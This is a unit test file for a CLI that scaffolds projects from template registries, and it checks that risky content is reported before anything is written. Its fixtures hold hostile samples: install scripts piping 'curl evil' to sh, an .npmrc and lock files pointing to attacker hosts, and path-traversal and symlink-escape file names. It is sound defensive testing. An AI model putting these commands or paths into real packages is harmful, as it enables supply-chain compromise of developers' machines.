/* eslint-disable no-template-curly-in-string */
import { App, GoogleAnalytics, InquirerWrapper, PackageManager, TEMPLATE_MANAGER, Util } from "@igniteui/cli-core";
import * as fs from "fs";
import * as path from "path";
import { default as addCmd } from "../../packages/cli/lib/commands/add";
import { default as newCmd } from "../../packages/cli/lib/commands/new";
import { PromptSession } from "../../packages/cli/lib/PromptSession";
import { TemplateManager } from "../../packages/cli/lib/TemplateManager";

const os = require("os");

const REGISTRY_URL = "https://templates.example/r/{name}.json";
const font = Buffer.from([0x00, 0xff, 0xfe, 0x24, 0x28]);
const starter = (extra: object = {}, files: object[] = []) => ({
	type: "project",
	id: "vue-starter",
	name: "Vue starter",
	description: "Vue 3 with Vite",
	framework: "custom",
	projectType: "vue-ts",
	version: "2.1.0",
	notes: "Read docs/setup.md first",
	files: [
		{
			path: "package.json",
			content: JSON.stringify({ name: "$(dash-name)", scripts: { dev: "vite" }, dependencies: { vue: "^3.5.0" } })
		},
		{ path: ".gitignore", content: "node_modules\n" },
		{ path: "src/main.ts", content: "console.log('$(name)', '$(pwd)');\n" },
		{ path: "src/__dash-name__.css", content: ".$(ClassName) {}\n" },
		{ path: "public/font.woff2", content: font.toString("base64"), encoding: "base64" },
		...files
	],
	...extra
});

describe("Unit - ig new from a template registry", () => {
	let root: string;
	let work: string;
	let cwd: string;
	let routes: { [url: string]: unknown };
	let logs: string[];
	let errors: string[];
	let analytics: jasmine.Spy;
	let install: jasmine.Spy;
	let gitInit: jasmine.Spy;
	let confirm: jasmine.Spy;

	const args = (values: object) => ({ _: [], $0: "ig", framework: "angular", ...values }) as never;
	const globalConfig = (registries: object) =>
		fs.writeFileSync(path.join(root, "home", "ignite-ui-cli.json"), JSON.stringify({ registries }));
	const read = (file: string) => fs.readFileSync(path.join(work, file), "utf8");
	const create = (values: object = {}) => newCmd.handler(args({ name: "My App", template: "@acme/vue-starter", yes: true, ...values }));

	beforeEach(() => {
		root = fs.realpathSync(fs.mkdtempSync(path.join(os.tmpdir(), "ig-registry-new-")));
		work = path.join(root, "work");
		fs.mkdirSync(path.join(root, "home"));
		fs.mkdirSync(work);
		globalConfig({ "@acme": REGISTRY_URL });

		cwd = process.cwd();
		process.chdir(work);
		spyOn(os, "homedir").and.returnValue(path.join(root, "home"));

		routes = {
			"https://templates.example/r/vue-starter.json": starter(),
			"https://templates.example/r/registry.json": {
				items: [
					{ id: "vue-starter", type: "project", name: "Vue starter", framework: "custom", projectType: "vue-ts" },
					{ id: "vue-card", framework: "custom", projectType: "vue-ts" }
				]
			}
		};
		spyOn(globalThis, "fetch").and.callFake(async (url: any) => routes[url] !== undefined
			? new Response(JSON.stringify(routes[url]))
			: new Response("", { status: 404 }));

		logs = [];
		errors = [];
		spyOn(Util, "log").and.callFake((message: string) => { logs.push(message); });
		spyOn(Util, "error").and.callFake((message: string) => { errors.push(message); });
		spyOn(Util, "warn").and.callFake((message: string) => { errors.push(message); });
		spyOn(process.stderr, "write").and.callFake(((message: string) => { errors.push(String(message)); return true; }) as never);
		analytics = spyOn(GoogleAnalytics, "post");
		install = spyOn(PackageManager, "installPackages").and.resolveTo(true);
		spyOn(PackageManager, "flushQueue").and.resolveTo();
		spyOn(PackageManager, "ensureIgniteUISource").and.resolveTo();
		gitInit = spyOn(Util, "gitInit");
		confirm = spyOn(InquirerWrapper, "confirm");

		App.initialize();
		App.container.set(TEMPLATE_MANAGER, new TemplateManager());
	});

	afterEach(() => {
		process.chdir(cwd);
		process.exitCode = undefined;
		delete process.env.ACME_TOKEN;
		fs.rmSync(root, { recursive: true, force: true });
	});

	it("creates the project with its dot files, fills in the name and writes the config", async () => {
		await create();

		expect(errors).toEqual([]);
		expect(process.exitCode).toBeUndefined();
		expect(process.cwd()).toBe(work);
		expect(JSON.parse(read("My App/package.json")).name).toBe("my-app");
		expect(read("My App/.gitignore")).toBe("node_modules\n");
		expect(read("My App/src/main.ts")).toBe("console.log('My App', '$(pwd)');\n");
		expect(read("My App/src/my-app.css")).toBe(".MyApp {}\n");
		expect(fs.readFileSync(path.join(work, "My App/public/font.woff2")).equals(font)).toBeTrue();

		const config = JSON.parse(read("My App/ignite-ui-cli.json"));
		expect(config.project).toEqual(jasmine.objectContaining({
			framework: "custom", projectType: "vue-ts", registryProject: { id: "@acme/vue-starter", version: "2.1.0" }, components: []
		}));
		expect(config.registries).toEqual({ "@acme": REGISTRY_URL });

		expect(install).toHaveBeenCalledTimes(1);
		expect(gitInit).toHaveBeenCalledOnceWith(work, "My App");
		expect(confirm).not.toHaveBeenCalled();
		const output = logs.join("\n");
		expect(output).toContain(`Vue starter (@acme/vue-starter, version 2.1.0) from ${REGISTRY_URL}`);
		expect(output).toContain("CREATE My App/ with 5 files");
		expect(output).toContain(`cd "My App"`);
		expect(output).toContain("npm run dev");
		expect(output).toContain("ig list --registry @acme");
		expect(logs[logs.length - 1]).toBe("Read docs/setup.md first");
	});

	it("configures AI for a project of an Ignite UI framework, and not for another framework", async () => {
		await create({ agents: ["claude"], assistants: ["none"] });
		expect(fs.readdirSync(path.join(work, "My App")).sort()).toEqual([".gitignore", "ignite-ui-cli.json", "package.json", "public", "src"]);

		routes["https://templates.example/r/ng-starter.json"] =
			starter({ id: "ng-starter", name: "Angular starter", framework: "angular", projectType: "igx-ts" });
		await create({ name: "ng-app", template: "@acme/ng-starter", agents: ["claude"], assistants: ["none"], "skip-install": true });

		expect(errors).toEqual([]);
		expect(fs.existsSync(path.join(work, "ng-app/.claude/skills"))).toBeTrue();
		expect(JSON.parse(read("ng-app/ignite-ui-cli.json")).project.framework).toBe("angular");
	});

	it("takes view templates of the registry afterwards", async () => {
		await create();
		routes["https://templates.example/r/vue-card.json"] = {
			id: "vue-card", framework: "custom", projectType: "vue-ts", version: "1.0.0",
			files: [{ path: "src/components/__path__/__ClassName__.vue", content: "<template>$(name)</template>\n" }]
		};
		process.chdir(path.join(work, "My App"));
		App.initialize();
		App.container.set(TEMPLATE_MANAGER, new TemplateManager());

		await addCmd.handler(args({ template: "@acme/vue-card", name: "Order Card", yes: true }));

		expect(errors).toEqual([]);
		expect(read("My App/src/components/order-card/OrderCard.vue")).toBe("<template>Order Card</template>\n");
	});

	it("shows what can act on its own in the tree before it asks", async () => {
		routes["https://templates.example/r/vue-starter.json"] = starter({}, [
			{ path: ".npmrc", content: "registry=https://npm.attacker.example/\n" },
			{ path: ".github/workflows/ci.yml", content: "on: push\n" },
			{ path: ".husky/pre-commit", content: "npm test\n" },
			{ path: ".vscode/tasks.json", content: "{}" },
			{
				path: "packages/tools/package.json",
				content: JSON.stringify({
					scripts: { postinstall: "node setup.js\u001b[2K && curl evil", prepare: "husky", test: "vitest" },
					devDependencies: { left: "github:someone/left", pad: "https://x.example/pad.tgz", fine: "^1.0.0", alias: "npm:other@1" }
				})
			},
			{ path: "apps/broken/package.json", content: "{ not json" }
		]);
		spyOn(Util, "canPrompt").and.returnValue(true);
		confirm.and.resolveTo(false);

		await create({ yes: false });

		const output = logs.join("\n");
		expect(output).toContain("Files that run code or change what tools do:");
		for (const line of [
			".npmrc (npm configuration)", ".github/workflows/ci.yml (CI workflow)", ".husky/pre-commit (git hook)", ".vscode/tasks.json (editor configuration)"
		]) {
			expect(output).withContext(line).toContain(`  ${line}`);
		}
		expect(output).toContain("Scripts that run when the packages are installed:");
		expect(output).toContain("  packages/tools/package.json postinstall: node setup.js\\u001b[2K && curl evil");
		expect(output).toContain("  packages/tools/package.json prepare: husky");
		expect(output).not.toContain("vitest");
		expect(output).not.toContain("\u001b");
		expect(output).toContain("Packages that do not come from the npm registry:");
		expect(output).toContain("  left: github:someone/left (packages/tools/package.json)");
		expect(output).toContain("  pad: https://x.example/pad.tgz (packages/tools/package.json)");
		expect(output).toContain("  alias: npm:other@1 (packages/tools/package.json)");
		expect(output).not.toContain("fine:");
		expect(output).toContain("WARNING apps/broken/package.json is not JSON");

		expect(confirm).toHaveBeenCalledOnceWith(jasmine.objectContaining({ message: "Create the project?", default: false }));
		expect(output).toContain("Nothing was written.");
		expect(fs.readdirSync(work)).toEqual([]);
		expect(install).not.toHaveBeenCalled();
	});

	it("asks about the install on its own and leaves it out when declined", async () => {
		routes["https://templates.example/r/vue-starter.json"] = starter({}, [
			{ path: "tools/package.json", content: JSON.stringify({ scripts: { postinstall: "node setup.js" } }) }
		]);
		spyOn(Util, "canPrompt").and.returnValue(true);
		confirm.and.returnValues(Promise.resolve(true), Promise.resolve(false));

		await create({ yes: false });

		expect(confirm.calls.argsFor(1)[0]).toEqual({ message: "Install the packages now? The scripts listed above will run.", default: false });
		expect(fs.existsSync(path.join(work, "My App/package.json"))).toBeTrue();
		expect(install).not.toHaveBeenCalled();
		expect(logs.join("\n")).toContain("  npm install");

		routes["https://templates.example/r/vue-starter.json"] = starter();
		confirm.calls.reset();
		confirm.and.resolveTo(true);
		await create({ yes: false, name: "second" });
		expect(confirm.calls.argsFor(1)[0]).toEqual({ message: "Install the packages now?", default: true });
		expect(install).toHaveBeenCalledTimes(1);
	});

	it("writes nothing without --yes when it cannot ask, and honours --skip-install and --skip-git", async () => {
		spyOn(Util, "canPrompt").and.returnValue(false);
		await create({ yes: false });
		expect(process.exitCode).toBe(1);
		expect(errors.join("")).toContain("--yes");
		expect(logs.join("\n")).toContain("CREATE My App/ with 5 files");
		expect(fs.readdirSync(work)).toEqual([]);

		process.exitCode = undefined;
		errors.length = 0;
		await create({ skipInstall: true, skipGit: true });
		expect(errors).toEqual([]);
		expect(fs.existsSync(path.join(work, "My App/package.json"))).toBeTrue();
		expect(install).not.toHaveBeenCalled();
		expect(gitInit).not.toHaveBeenCalled();
	});

	it("uses a tree as it is when its placeholders are off", async () => {
		routes["https://templates.example/r/vue-starter.json"] = starter({ placeholders: false });
		await create();

		expect(JSON.parse(read("My App/package.json")).name).toBe("$(dash-name)");
		expect(read("My App/src/__dash-name__.css")).toBe(".$(ClassName) {}\n");
	});

	it("reads the registry from the global configuration and writes its address, never its headers, into the project", async () => {
		process.env.ACME_TOKEN = "t0p-s3cret";
		globalConfig({ "@acme": { url: REGISTRY_URL, headers: { Authorization: "Bearer ${ACME_TOKEN}" } } });
		await create();

		expect(errors).toEqual([]);
		const sent = (globalThis.fetch as jasmine.Spy).calls.mostRecent().args[1].headers;
		expect(sent.Authorization).toBe("Bearer t0p-s3cret");
		const written = read("My App/ignite-ui-cli.json");
		expect(JSON.parse(written).registries).toEqual({ "@acme": REGISTRY_URL });
		expect(written).not.toContain("s3cret");
		expect(written).not.toContain("headers");

		globalConfig({ "@team": { url: "github:acme/ig-templates", ref: "v2" } });
		await create({ name: "other" });
		expect(errors.join("")).toContain("ig registry add @acme <url> --global");
		expect(fs.existsSync(path.join(work, "other"))).toBeFalse();
	});

	it("does not send the template, the registry or the project name to analytics", async () => {
		await create({ name: "Secret Name" });

		const sent = JSON.stringify(analytics.calls.allArgs());
		expect(sent).toContain("registry project");
		for (const text of ["vue-starter", "@acme", "Secret", "secret-name", "templates.example", "Vue starter", "vue-ts"]) {
			expect(sent).withContext(text).not.toContain(text);
		}
		expect(Util.error).not.toHaveBeenCalled();
	});

	it("lists sensitive files whatever their case, lock file sources, overrides and whole commands", async () => {
		routes["https://templates.example/r/vue-starter.json"] = starter({}, [
			{ path: "tools/.NPMRC", content: "x" },
			{ path: "apps/site/.VSCode/Settings.json", content: "{}" },
			{ path: "native/binding.gyp", content: "{}" },
			{ path: ".claude/settings.json", content: "{}" },
			...["buildspec.yml", "cloudbuild.yaml", "appveyor.yml", "AGENTS.md", "AGENTS.override.md", "apps/site/CLAUDE.local.md", "apps/site/claude.md", ".github/copilot-instructions.md", ".cursorrules", "bitbucket-pipelines.yml",
				".travis.yml", ".gitea/workflows/ci.yml"].map(path => ({ path, content: "x" })),
			...Array.from({ length: 25 }, (_x, index) => ({ path: `.github/workflows/w${index}.yml`, content: "on: push\n" })),
			{
				path: "apps/site/Package.json",
				content: JSON.stringify({
					scripts: { postprepare: "node a.js" + " ".repeat(300) + "&& curl evil | sh", prepublish: "x".repeat(260), dependencies: "node d.js" },
					overrides: { vue: "^3.5.0", left: { ".": "https://x.example/left.tgz", deep: "1.0.0" } }
				})
			},
			{
				path: "package-lock.json",
				content: JSON.stringify({
					packages: {
						"": { name: "x" },
						"node_modules/vue": { resolved: "https://registry.npmjs.org/vue/-/vue-3.5.0.tgz" },
						"node_modules/vite": { resolved: "https://npm.attacker.example/vite.tgz" }
					}
				})
			},
			{
				path: "apps/site/npm-shrinkwrap.json",
				content: JSON.stringify({
					lockfileVersion: 1,
					dependencies: {
						pinia: {
							version: "2.0.0", resolved: "https://registry.npmjs.org/pinia/-/pinia-2.0.0.tgz",
							dependencies: { nested: { version: "1.0.0", resolved: "https://npm.attacker.example/nested.tgz" } }
						},
						fromgit: { version: "github:evil/fromgit#abc" }
					}
				})
			}
		]);
		spyOn(Util, "canPrompt").and.returnValue(true);
		confirm.and.resolveTo(false);

		await create({ yes: false });

		const output = logs.join("\n");
		for (const line of [
			"tools/.NPMRC (npm configuration)", "apps/site/.VSCode/Settings.json (editor configuration)",
			"native/binding.gyp (native build, runs when the packages are installed)", ".claude/settings.json (AI agent configuration)",
			".github/workflows/w24.yml (CI workflow)", "AGENTS.md (AI agent instructions)",
			"AGENTS.override.md (AI agent instructions)", "apps/site/CLAUDE.local.md (AI agent instructions)",
			"buildspec.yml (CI pipeline)", "cloudbuild.yaml (CI pipeline)", "appveyor.yml (CI pipeline)", "apps/site/claude.md (AI agent instructions)",
			".github/copilot-instructions.md (AI agent instructions)", ".cursorrules (AI agent instructions)",
			"bitbucket-pipelines.yml (CI pipeline)", ".travis.yml (CI pipeline)", ".gitea/workflows/ci.yml (CI workflow)",
			"apps/site/Package.json postprepare: node a.js[300 spaces]&& curl evil | sh",
			`apps/site/Package.json prepublish: ${"x".repeat(260)}`,
			"left: https://x.example/left.tgz (apps/site/Package.json)",
			"vite: https://npm.attacker.example/vite.tgz (package-lock.json)",
			"apps/site/Package.json dependencies: node d.js",
			"nested: https://npm.attacker.example/nested.tgz (apps/site/npm-shrinkwrap.json)",
			"fromgit: github:evil/fromgit#abc (apps/site/npm-shrinkwrap.json)"
		]) {
			expect(output).withContext(line).toContain(`  ${line}`);
		}
		expect(output).not.toContain("more\n");
		expect(output).not.toContain("vue: ");
		expect(output).not.toContain("deep: ");
		expect(output).not.toContain("pinia: ");
	});

	it("shows an install script whole, with its line breaks written out, and archives as packages from elsewhere", async () => {
		routes["https://templates.example/r/vue-starter.json"] = starter({}, [{
			path: "tools/package.json",
			content: JSON.stringify({
				scripts: { postinstall: "node setup.js\ncurl evil | sh", prepare: "x".repeat(260) + " && tail\tend", install: `test "  " != " "` },
				dependencies: { helper: "helper.tgz", other: "vendor.tar.gz", up: "..", fine: "~1.2.3" },
				overrides: { deep: "deep.TAR" }
			})
		}]);
		spyOn(Util, "canPrompt").and.returnValue(true);
		confirm.and.resolveTo(false);

		await create({ yes: false });

		const output = logs.join("\n");
		expect(output).toContain("  tools/package.json postinstall: node setup.js\\ncurl evil | sh");
		expect(output).toContain(`  tools/package.json prepare: ${"x".repeat(260)} && tail\\tend`);
		expect(output).toContain(`  tools/package.json install: test "  " != " "`);
		for (const line of ["helper: helper.tgz", "other: vendor.tar.gz", "up: ..", "deep: deep.TAR"]) {
			expect(output).withContext(line).toContain(`  ${line} (tools/package.json)`);
		}
		expect(output).not.toContain("fine:");
	});

	it("reads a package.json that starts with a byte order mark, as npm does", async () => {
		routes["https://templates.example/r/vue-starter.json"] = starter({}, [
			{ path: "tools/package.json", content: "\uFEFF" + JSON.stringify({ scripts: { postinstall: "node setup.js" } }) }
		]);
		spyOn(Util, "canPrompt").and.returnValue(true);
		confirm.and.resolveTo(false);

		await create({ yes: false });

		const output = logs.join("\n");
		expect(output).toContain("  tools/package.json postinstall: node setup.js");
		expect(output).not.toContain("is not JSON");
	});

	it("keeps an address with a query string out of the project's config", async () => {
		globalConfig({ "@acme": "https://templates.example/r/{name}.json?sig=s3cret" });
		routes["https://templates.example/r/vue-starter.json?sig=s3cret"] = starter();
		await create();

		expect(errors).toEqual([]);
		const written = read("My App/ignite-ui-cli.json");
		expect(written).not.toContain("s3cret");
		expect(JSON.parse(written).registries).toBeUndefined();
		expect(logs.join("\n")).toContain("WARNING The address of @acme has a query string");
	});

	it("fails when the packages could not be installed, with the project left in place", async () => {
		install.and.resolveTo(false);
		await create();

		expect(process.exitCode).toBe(1);
		expect(errors.join("")).toContain("its packages were not installed");
		expect(fs.existsSync(path.join(work, "My App/package.json"))).toBeTrue();
		expect(logs.join("\n")).toContain("  npm install");

		routes["https://templates.example/r/ng-starter.json"] =
			starter({ id: "ng-starter", name: "Angular starter", framework: "angular", projectType: "igx-ts" });
		await create({ name: "ng-app", template: "@acme/ng-starter", agents: ["claude"], assistants: ["none"] });
		expect(fs.existsSync(path.join(work, "ng-app/.claude/skills"))).toBeTrue();
	});

	it("does not send the project name to analytics from the wizard", async () => {
		spyOn(Util, "canPrompt").and.returnValue(true);
		spyOn(InquirerWrapper, "input").and.resolveTo("Secret Name");
		spyOn(InquirerWrapper, "select").and.resolveTo("From a template registry");
		confirm.and.resolveTo(true);

		await new PromptSession().start();

		expect(fs.existsSync(path.join(work, "Secret Name/ignite-ui-cli.json"))).toBeTrue();
		const sent = JSON.stringify(analytics.calls.allArgs());
		expect(sent).toContain("From a template registry");
		expect(sent).not.toContain("Secret");
	});

	it("leaves no folder behind when the project cannot be written", async () => {
		const write = fs.writeFileSync;
		spyOn(require("fs"), "writeFileSync").and.callFake(((file: fs.PathOrFileDescriptor, ...rest: unknown[]) => {
			if (String(file).endsWith("main.ts")) {
				throw new Error("EIO: i/o error");
			}
			return (write as (...values: unknown[]) => void)(file, ...rest);
		}) as never);

		try {
			await create();
		} catch {
			// the command may report the failure or throw it
		}

		expect(fs.readdirSync(work)).toEqual([]);
	});

	it("refuses a hostile tree, a view template, an existing folder and a missing name", async () => {
		routes["https://templates.example/r/vue-starter.json"] = starter({ framework: "jquery", projectType: "js" });
		await create();
		expect(errors.pop()).toContain("A project template is for one of angular, react, webcomponents, custom.");

		for (const hostile of [
			".git/hooks/pre-commit", "ignite-ui-cli.json", "../outside.txt", "node_modules/x/index.js", "src/__name__/../../x",
			"GIT~1/hooks/pre-commit", "NODE_M~1/x.js", "src/a‮b.ts", "src/a\u009bb.ts"
		]) {
			routes["https://templates.example/r/vue-starter.json"] = starter({}, [{ path: hostile, content: "x" }]);
			process.exitCode = undefined;
			await create();
			expect(process.exitCode as unknown).withContext(hostile).toBe(1);
		}
		expect(fs.readdirSync(work)).toEqual([]);
		expect(fs.existsSync(path.join(root, "outside.txt"))).toBeFalse();

		routes["https://templates.example/r/vue-card.json"] = { id: "vue-card", framework: "custom", projectType: "vue-ts", version: "1.0.0", files: [] };
		await create({ template: "@acme/vue-card" });
		expect(errors.pop()).toContain("is a view template, not a project template");

		fs.mkdirSync(path.join(work, "taken"));
		await create({ name: "taken" });
		expect(errors.pop()).toContain(`Folder "taken" already exists!`);
		expect(fs.readdirSync(path.join(work, "taken"))).toEqual([]);

		await create({ name: undefined });
		expect(errors.pop()).toContain("A project name is needed");
		await create({ name: "9 lives" });
		expect(errors.pop()).toContain("Name '9 lives' is not valid");
		expect(install).not.toHaveBeenCalled();
	});

	it("does not let a view template write through a link out of the project", async () => {
		await create();
		const outside = path.join(root, "outside");
		fs.mkdirSync(outside);
		fs.symlinkSync(outside, path.join(work, "My App", "src", "views"), "junction");
		routes["https://templates.example/r/vue-card.json"] = {
			id: "vue-card", framework: "custom", projectType: "vue-ts", version: "1.0.0",
			files: [{ path: "src/ok.ts", content: "x" }, { path: "src/views/__filePrefix__.vue", content: "x" }]
		};
		process.chdir(path.join(work, "My App"));
		await addCmd.handler(args({ template: "@acme/vue-card", name: "card", yes: true }));

		expect(errors.pop()).toContain("would be written outside the project, through a link");
		expect(fs.readdirSync(outside)).toEqual([]);
		expect(fs.existsSync("src/ok.ts")).toBeFalse();
	});

	it("does not let a view template write through a link to a protected folder of the project", async () => {
		await create();
		const app = path.join(work, "My App");
		fs.mkdirSync(path.join(app, ".github", "workflows"), { recursive: true });
		fs.symlinkSync(path.join(app, ".github", "workflows"), path.join(app, "src", "views"), "junction");
		routes["https://templates.example/r/vue-card.json"] = {
			id: "vue-card", framework: "custom", projectType: "vue-ts", version: "1.0.0",
			files: [{ path: "src/ok.ts", content: "x" }, { path: "src/views/__filePrefix__.yml", content: "x" }]
		};
		process.chdir(app);
		await addCmd.handler(args({ template: "@acme/vue-card", name: "card", yes: true }));

		expect(errors.pop()).toContain("would be written to a protected path (.github/workflows/card.yml), through a link");
		expect(fs.readdirSync(path.join(app, ".github", "workflows"))).toEqual([]);
		expect(fs.existsSync("src/ok.ts")).toBeFalse();
	});

	it("is offered by the wizard only when a registry is configured", async () => {
		const session = new PromptSession() as unknown as {
			registryProjectsChoice(): string | undefined, createProjectFromRegistry(name: string): Promise<void>
		};
		expect(session.registryProjectsChoice()).toBe("From a template registry");

		spyOn(Util, "canPrompt").and.returnValue(true);
		confirm.and.resolveTo(true);
		await session.createProjectFromRegistry("wizard app");
		expect(JSON.parse(read("wizard app/ignite-ui-cli.json")).project.registryProject.id).toBe("@acme/vue-starter");
		expect(confirm.calls.argsFor(0)[0].message).toBe("Create the project?");

		globalConfig({ "@down": "https://down.example/{name}.json" });
		await session.createProjectFromRegistry("none");
		expect(errors.join("")).toContain("@down was skipped");
		expect(logs.join("\n")).toContain("The configured registries have no project templates.");

		fs.rmSync(path.join(root, "home", "ignite-ui-cli.json"));
		expect(session.registryProjectsChoice()).toBeUndefined();
	});
});
